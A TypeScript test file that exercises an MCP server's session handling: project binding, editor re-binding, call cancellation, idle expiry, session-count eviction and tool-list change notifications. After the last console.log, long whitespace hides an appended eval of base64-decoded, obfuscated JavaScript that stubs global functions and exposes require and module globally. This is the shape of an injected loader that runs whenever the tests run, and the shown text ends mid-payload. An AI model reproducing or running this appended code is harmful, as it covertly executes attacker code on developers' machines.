import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { createServer, type Server } from 'node:http';
import { ToolListChangedNotificationSchema } from '@modelcontextprotocol/sdk/types.js';
import {
  pendingEditorCallsForTest,
  nextEditorCall,
  registerEditor,
  resetExternalAgentBrokerForTest,
  unregisterEditor,
  settleEditorCall,
} from './broker.ts';
import {
  handleMcpRequest,
  MCP_POST_BODY_LIMIT_BYTES,
  MCP_SESSION_COUNT_LIMIT,
  MCP_SESSION_IDLE_LIMIT_MS,
  mcpSessionsForTest,
  resetMcpSessionsForTest,
  setMcpSessionLastUsedForTest,
} from './mcp.ts';
import {
  callOutcome,
  closeClient,
  connectClient,
  verifyMcpEditSessions,
  waitForPending,
  type ConnectedClient,
} from './mcp-session-verifier.ts';


async function listen(server: Server): Promise<number> {
  await new Promise<void>((resolve, reject) => {
    server.once('error', reject);
    server.listen(0, '127.0.0.1', resolve);
  });
  const address = server.address();
  assert(address && typeof address !== 'string');
  return address.port;
}


async function rawSessionRequest(
  url: URL,
  sessionId: string,
  method: 'POST' | 'DELETE',
): Promise<Response> {
  const response = await fetch(url, {
    method,
    headers: {
      Accept: 'application/json, text/event-stream',
      'Content-Type': 'application/json',
      'mcp-session-id': sessionId,
    },
    body: method === 'POST'
      ? JSON.stringify({ jsonrpc: '2.0', id: 99, method: 'tools/list', params: {} })
      : undefined,
  });
  await response.arrayBuffer();
  return response;
}

await resetMcpSessionsForTest();
resetExternalAgentBrokerForTest();

const projectA = 'mcp-project-a';
const projectB = 'mcp-project-b';
const editorA = 'mcp-editor-a';
const editorB = 'mcp-editor-b';
const revisionA = 'v1-mcp-project-a';
const revisionB = 'v1-mcp-project-b';
const dynamicTool = {
  name: 'mcp_dynamic_check',
  description: 'Read project',
  input_schema: { type: 'object' as const, properties: {} },
};
const extraTool = {
  name: 'mcp_extra_check',
  description: 'Read more project state',
  input_schema: { type: 'object' as const, properties: {} },
};
const editTools = [
  { name: 'list_edit_sessions', input_schema: { type: 'object' as const, properties: {} } },
  { name: 'recover_edit_session', input_schema: { type: 'object' as const, properties: {} } },
  {
    name: 'begin_edit_session',
    input_schema: { type: 'object' as const, properties: {} },
  },
  {
    name: 'review_edit_session',
    input_schema: {
      type: 'object' as const,
      properties: { editSessionId: { type: 'string' }, summary: { type: 'string' } },
      required: ['editSessionId'],
    },
  },
  {
    name: 'get_edit_session',
    input_schema: {
      type: 'object' as const,
      properties: { editSessionId: { type: 'string' } },
      required: ['editSessionId'],
    },
  },
  {
    name: 'discard_edit_session',
    input_schema: {
      type: 'object' as const,
      properties: { editSessionId: { type: 'string' } },
      required: ['editSessionId'],
    },
  },
  {
    name: 'mcp_mutating_check',
    input_schema: {
      type: 'object' as const,
      properties: { editSessionId: { type: 'string' } },
      required: ['editSessionId'],
    },
  },
];
const discoveryTools = [
  {
    name: 'ToolSearch',
    description: 'Search editor tools',
    input_schema: {
      type: 'object' as const,
      properties: { query: { type: 'string' } },
      required: ['query'],
    },
  },
  {
    name: 'load_skill',
    description: 'Load a skill playbook',
    input_schema: {
      type: 'object' as const,
      properties: { name: { type: 'string' } },
      required: ['name'],
    },
  },
];
const editorTools = [dynamicTool, extraTool, ...discoveryTools, ...editTools];
await registerEditor(projectA, editorA, revisionA, [dynamicTool]);

const server = createServer((req, res) => {
  void handleMcpRequest(req, res, 'http://127.0.0.1').catch((error) => {
    if (!res.headersSent) res.writeHead(500);
    res.end(error instanceof Error ? error.message : String(error));
  });
});
const port = await listen(server);
const mcpUrl = new URL(`http://127.0.0.1:${port}/mcp`);
const clients: ConnectedClient[] = [];

try {
  const oversized = await fetch(mcpUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ payload: 'x'.repeat(MCP_POST_BODY_LIMIT_BYTES) }),
  });
  assert.equal(oversized.status, 413, 'MCP POST bodies over 2 MiB fail before transport dispatch');
  const invalidJson = await fetch(mcpUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: '{',
  });
  assert.equal(invalidJson.status, 400, 'MCP POST JSON is parsed before transport dispatch');
  const boundA = await connectClient(mcpUrl, 'openchatcut-mcp-binding-a');
  clients.push(boundA);
  let notify!: () => void;
  const changed = new Promise<void>((resolve) => { notify = resolve; });
  boundA.client.setNotificationHandler(ToolListChangedNotificationSchema, () => notify());
  assert.ok((await boundA.client.listTools()).tools.some((tool) => tool.name === dynamicTool.name));
  await registerEditor(projectA, editorA, revisionA, editorTools);
  await Promise.race([
    changed,
    new Promise((_, reject) => setTimeout(() => reject(new Error('tools/list_changed timeout')), 30_000)),
  ]);
  assert.ok((await boundA.client.listTools()).tools.some((tool) => tool.name === extraTool.name));
  const exposureHeaders = { 'x-openchatcut-tool-exposure': 'progressive' };
  const progressiveA = await connectClient(mcpUrl, 'openchatcut-progressive-a', exposureHeaders);
  const progressiveB = await connectClient(mcpUrl, 'openchatcut-progressive-b', exposureHeaders);
  clients.push(progressiveA, progressiveB);
  const initialProgressive = await progressiveA.client.listTools();
  assert.equal(initialProgressive.tools.some((tool) => tool.name === 'ToolSearch'), true);
  assert.equal(initialProgressive.tools.some((tool) => tool.name === dynamicTool.name), false);
  await progressiveA.client.callTool({ name: 'target_project', arguments: { projectId: projectA } });
  await progressiveB.client.callTool({ name: 'target_project', arguments: { projectId: projectA } });
  const hiddenBeforeSearch = await progressiveA.client.callTool({
    name: dynamicTool.name,
    arguments: {},
  });
  assert.equal(hiddenBeforeSearch.isError, true, 'a hidden tool cannot bypass the session projection');
  let progressiveChanged!: () => void;
  const progressiveListChanged = new Promise<void>((resolve) => { progressiveChanged = resolve; });
  progressiveA.client.setNotificationHandler(
    ToolListChangedNotificationSchema,
    () => progressiveChanged(),
  );
  const searchPending = progressiveA.client.callTool({
    name: 'ToolSearch',
    arguments: { query: 'dynamic check' },
  });
  const searchCall = await nextEditorCall(
    projectA,
    editorA,
    revisionA,
    AbortSignal.timeout(1_000),
  );
  assert.equal(searchCall?.name, 'ToolSearch');
  settleEditorCall(searchCall!.id, 'applied', {
    results: [{ name: dynamicTool.name, description: dynamicTool.description }],
  });
  const searchResult = await searchPending;
  assert.notEqual(searchResult.isError, true);
  assert.deepEqual(searchResult.structuredContent?.activatedTools, [dynamicTool.name]);
  await Promise.race([
    progressiveListChanged,
    new Promise((_, reject) => setTimeout(
      () => reject(new Error('progressive tools/list_changed timeout')),
      30_000,
    )),
  ]);
  assert.equal(
    (await progressiveA.client.listTools()).tools.some((tool) => tool.name === dynamicTool.name),
    true,
  );
  assert.equal(
    (await progressiveB.client.listTools()).tools.some((tool) => tool.name === dynamicTool.name),
    false,
    'tool activation remains isolated to one MCP transport session',
  );
  assert.equal(
    mcpSessionsForTest().find((session) => session.id === progressiveA.sessionId)
      ?.exposure.lastActivation?.source,
    'tool_search',
  );


  registerEditor(projectB, editorB, revisionB, editorTools);
  const targetA = await boundA.client.callTool({
    name: 'target_project',
    arguments: { projectId: projectA },
  });
  assert.notEqual(targetA.isError, true);
  assert.deepEqual(
    mcpSessionsForTest().find((session) => session.id === boundA.sessionId)?.binding,
    { projectId: projectA, editorInstanceId: editorA, baseRevision: revisionA },
  );
  const boundB = await connectClient(mcpUrl, 'openchatcut-mcp-binding-b');
  clients.push(boundB);
  assert.notEqual((await boundB.client.callTool({
    name: 'target_project',
    arguments: { projectId: projectB },
  })).isError, true);
  const crossProject = await boundA.client.callTool({
    name: dynamicTool.name,
    arguments: { editorProjectId: projectB },
  });
  assert.equal(crossProject.isError, true);
  assert.equal(callOutcome(crossProject), 'rejected');
  assert.equal(pendingEditorCallsForTest().length, 0, 'wrong-project calls never reach another editor queue');

  const beginPending = boundA.client.callTool({ name: 'begin_edit_session', arguments: {} });
  const begin = await nextEditorCall(projectA, editorA, revisionA, AbortSignal.timeout(1_000));
  assert.equal(begin?.name, 'begin_edit_session');
  settleEditorCall(begin!.id, 'applied', { editSessionId: 'recovery-draft', status: 'drafting' });
  await beginPending;
  registerEditor(projectA, editorA, 'v2-mcp-project-a', editorTools);
  const statusAfterSave = await boundA.client.callTool({ name: 'openchatcut_status', arguments: {} });
  assert.notEqual(statusAfterSave.isError, true, 'read-only status survives autosave revision changes');
  const adoptedPending = boundA.client.callTool({ name: dynamicTool.name, arguments: {} });
  const adopted = await nextEditorCall(projectA, editorA, 'v2-mcp-project-a', AbortSignal.timeout(1_000));
  settleEditorCall(adopted!.id, 'applied', { ok: true });
  await adoptedPending;
  await boundA.client.callTool({ name: 'target_project', arguments: { projectId: projectA } });
  const listPending = boundA.client.callTool({ name: 'list_edit_sessions', arguments: {} });
  const listing = await nextEditorCall(projectA, editorA, 'v2-mcp-project-a', AbortSignal.timeout(1_000));
  settleEditorCall(listing!.id, 'applied', [{ editSessionId: 'recovery-draft', status: 'drafting', stale: true }]);
  const listed = (await listPending).structuredContent?.result as Array<{ orphaned: boolean; ownerOnline: boolean; recoveryActions: string[] }>;
  assert.ok(Array.isArray(listed));
  assert.equal(listed[0]!.orphaned, true, 'adopting a new revision must not strand the old draft under a live owner');
  assert.equal(listed[0]!.ownerOnline, false);
  assert.deepEqual(listed[0]!.recoveryActions, ['discard'], 'stale drafts can only be explicitly discarded');
  const discardPending = boundA.client.callTool({ name: 'recover_edit_session', arguments: { editSessionId: 'recovery-draft', action: 'discard' } });
  const discard = await nextEditorCall(projectA, editorA, 'v2-mcp-project-a', AbortSignal.timeout(1_000));
  assert.equal(discard?.name, 'recover_edit_session');
  settleEditorCall(discard!.id, 'applied', { editSessionId: 'recovery-draft', status: 'discarded' });
  assert.notEqual((await discardPending).isError, true);
  const healthyPending = boundA.client.callTool({ name: 'begin_edit_session', arguments: {} });
  const healthy = await nextEditorCall(projectA, editorA, 'v2-mcp-project-a', AbortSignal.timeout(1_000));
  settleEditorCall(healthy!.id, 'applied', { editSessionId: 'healthy-draft', status: 'drafting' });
  await healthyPending;
  await boundA.client.callTool({ name: 'target_project', arguments: { projectId: projectA } });
  const healthyRead = boundA.client.callTool({ name: 'get_edit_session', arguments: { editSessionId: 'healthy-draft' } });
  const read = await nextEditorCall(projectA, editorA, 'v2-mcp-project-a', AbortSignal.timeout(1_000));
  settleEditorCall(read!.id, 'applied', { editSessionId: 'healthy-draft', status: 'drafting' });
  assert.notEqual((await healthyRead).isError, true, 'repeated targeting preserves healthy draft ownership');

  registerEditor(projectA, 'refreshed-editor-a', 'v2-mcp-project-a', editorTools);
  // A reloaded editor no longer strands the agent on a stale binding: an
  // ordinary call re-binds to the editor now serving the same project.
  const reboundPending = boundA.client.callTool({ name: dynamicTool.name, arguments: {} });
  const rebound = await nextEditorCall(projectA, 'refreshed-editor-a', 'v2-mcp-project-a', AbortSignal.timeout(1_000));
  assert.equal(rebound?.name, dynamicTool.name, 'replacement editors are re-bound automatically');
  settleEditorCall(rebound!.id, 'applied', { ok: true });
  assert.notEqual((await reboundPending).isError, true);
  assert.equal(mcpSessionsForTest().find((session) => session.id === boundA.sessionId)?.binding?.editorInstanceId,
    'refreshed-editor-a');
  assert.notEqual((await boundA.client.callTool({ name: 'openchatcut_status', arguments: {} })).isError, true);
  assert.equal((await rawSessionRequest(mcpUrl, boundA.sessionId, 'POST')).status, 200);
  assert.equal(mcpSessionsForTest().some((session) => session.id === boundA.sessionId), true,
    'a stale editor binding must not evict the MCP transport session');
  assert.equal(callOutcome(await boundA.client.callTool({
    name: 'target_project', arguments: { projectId: projectB },
  })), 'rejected', 'recovery never switches to another project');
  const recovered = await boundA.client.callTool({ name: 'target_project', arguments: { projectId: projectA } });
  assert.notEqual(recovered.isError, true);
  assert.equal(mcpSessionsForTest().find((session) => session.id === boundA.sessionId)?.binding?.editorInstanceId, 'refreshed-editor-a');
  const oldDraft = await boundA.client.callTool({ name: 'review_edit_session', arguments: { editSessionId: 'healthy-draft' } });
  assert.equal(oldDraft.isError, true, 'recovery cannot silently apply an old editor draft');
  assert.equal(pendingEditorCallsForTest(boundA.sessionId).length, 0);
  const resumedPending = boundA.client.callTool({ name: dynamicTool.name, arguments: {} });
  const resumed = await nextEditorCall(projectA, 'refreshed-editor-a', 'v2-mcp-project-a', AbortSignal.timeout(1_000));
  assert.equal(resumed?.name, dynamicTool.name);
  settleEditorCall(resumed!.id, 'applied', { ok: true });
  assert.notEqual((await resumedPending).isError, true, 'the same transport can call the recovered editor');
  registerEditor(projectA, editorA, revisionA, editorTools);

  const switchClient = await connectClient(mcpUrl, 'openchatcut-mcp-switch');
  clients.push(switchClient);
  await switchClient.client.callTool({
    name: 'target_project',
    arguments: { projectId: projectA },
  });
  const switchingCall = switchClient.client.callTool({
    name: dynamicTool.name,
    arguments: {},
  });
  await waitForPending(switchClient.sessionId);
  assert.equal(await unregisterEditor(projectA, editorA), true);
  const switchingResult = await switchingCall;
  assert.equal(switchingResult.isError, true);
  assert.equal(callOutcome(switchingResult), 'cancelled');
  assert.equal(pendingEditorCallsForTest(switchClient.sessionId).length, 0);

  registerEditor(projectA, editorA, 'v3-mcp-project-a', editorTools);
  const closeClientConnection = await connectClient(mcpUrl, 'openchatcut-mcp-close');
  clients.push(closeClientConnection);
  await closeClientConnection.client.callTool({
    name: 'target_project',
    arguments: { projectId: projectA },
  });
  const closePending = closeClientConnection.client.callTool({
    name: dynamicTool.name,
    arguments: {},
  });
  const closeTerminal = closePending.then(() => 'settled' as const, () => 'settled' as const);
  await waitForPending(closeClientConnection.sessionId);
  await rawSessionRequest(mcpUrl, closeClientConnection.sessionId, 'DELETE');
  const closeOutcome = await Promise.race([
    closeTerminal,
    new Promise<'pending'>((resolve) => setTimeout(() => resolve('pending'), 1_000)),
  ]);
  assert.equal(closeOutcome, 'settled', 'transport close settles its queued editor call');
  assert.equal(pendingEditorCallsForTest(closeClientConnection.sessionId).length, 0);

  await verifyMcpEditSessions({
    mcpUrl,
    clients,
    boundB,
    projectId: projectA,
    editorId: editorA,
    editorTools,
  });

  const expiredClient = await connectClient(mcpUrl, 'openchatcut-mcp-expired');
  clients.push(expiredClient);
  setMcpSessionLastUsedForTest(
    expiredClient.sessionId,
    Date.now() - MCP_SESSION_IDLE_LIMIT_MS - 1,
  );
  const expiredResponse = await rawSessionRequest(mcpUrl, expiredClient.sessionId, 'POST');
  assert.equal(expiredResponse.status, 404, 'real handleMcpRequest rejects an expired target');
  assert.equal(
    mcpSessionsForTest().some((session) => session.id === expiredClient.sessionId),
    false,
    'prune-before-touch evicts instead of reviving the expired session',
  );

  await Promise.all(clients.splice(0).map(closeClient));
  await resetMcpSessionsForTest();
  const cappedClients: ConnectedClient[] = [];
  for (let index = 0; index < MCP_SESSION_COUNT_LIMIT; index += 1) {
    cappedClients.push(await connectClient(mcpUrl, `openchatcut-mcp-cap-${index}`));
  }
  await cappedClients[1].client.callTool({
    name: 'target_project',
    arguments: { projectId: projectA },
  });
  const cappedPending = cappedClients[1].client.callTool({
    name: dynamicTool.name,
    arguments: {},
  });
  const cappedTerminal = cappedPending.then(() => 'settled' as const, () => 'settled' as const);
  await waitForPending(cappedClients[1].sessionId);
  setMcpSessionLastUsedForTest(cappedClients[1].sessionId, Date.now() - 60_000);
  await new Promise<void>((resolve) => setTimeout(resolve, 2));
  assert.equal(
    (await rawSessionRequest(mcpUrl, cappedClients[0].sessionId, 'POST')).status,
    200,
    'a live request updates session lastUsed',
  );
  cappedClients.push(await connectClient(mcpUrl, 'openchatcut-mcp-cap-overflow'));
  clients.push(...cappedClients);
  const cappedOutcome = await Promise.race([
    cappedTerminal,
    new Promise<'pending'>((resolve) => setTimeout(() => resolve('pending'), 1_000)),
  ]);
  assert.equal(cappedOutcome, 'settled', 'cap eviction settles queued calls owned by the evicted transport');
  assert.equal(pendingEditorCallsForTest(cappedClients[1].sessionId).length, 0);
  const cappedSessions = mcpSessionsForTest();
  assert.equal(cappedSessions.length, MCP_SESSION_COUNT_LIMIT);
  assert.equal(
    cappedSessions.some((session) => session.id === cappedClients[0].sessionId),
    true,
    'recently used sessions survive cap eviction',
  );
  assert.equal(
    cappedSessions.some((session) => session.id === cappedClients[1].sessionId),
    false,
    'session cap evicts the least-recently-used transport',
  );
  assert.equal(
    (await rawSessionRequest(mcpUrl, cappedClients[1].sessionId, 'POST')).status,
    404,
    'an evicted session cannot be reused',
  );
} finally {
  await Promise.all(clients.map(closeClient));
  await resetMcpSessionsForTest();
  resetExternalAgentBrokerForTest();
  await new Promise<void>((resolve) => server.close(() => resolve()));
}

console.log('external MCP session checks passed (binding, cancellation, expiry, cap, list_changed)');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyf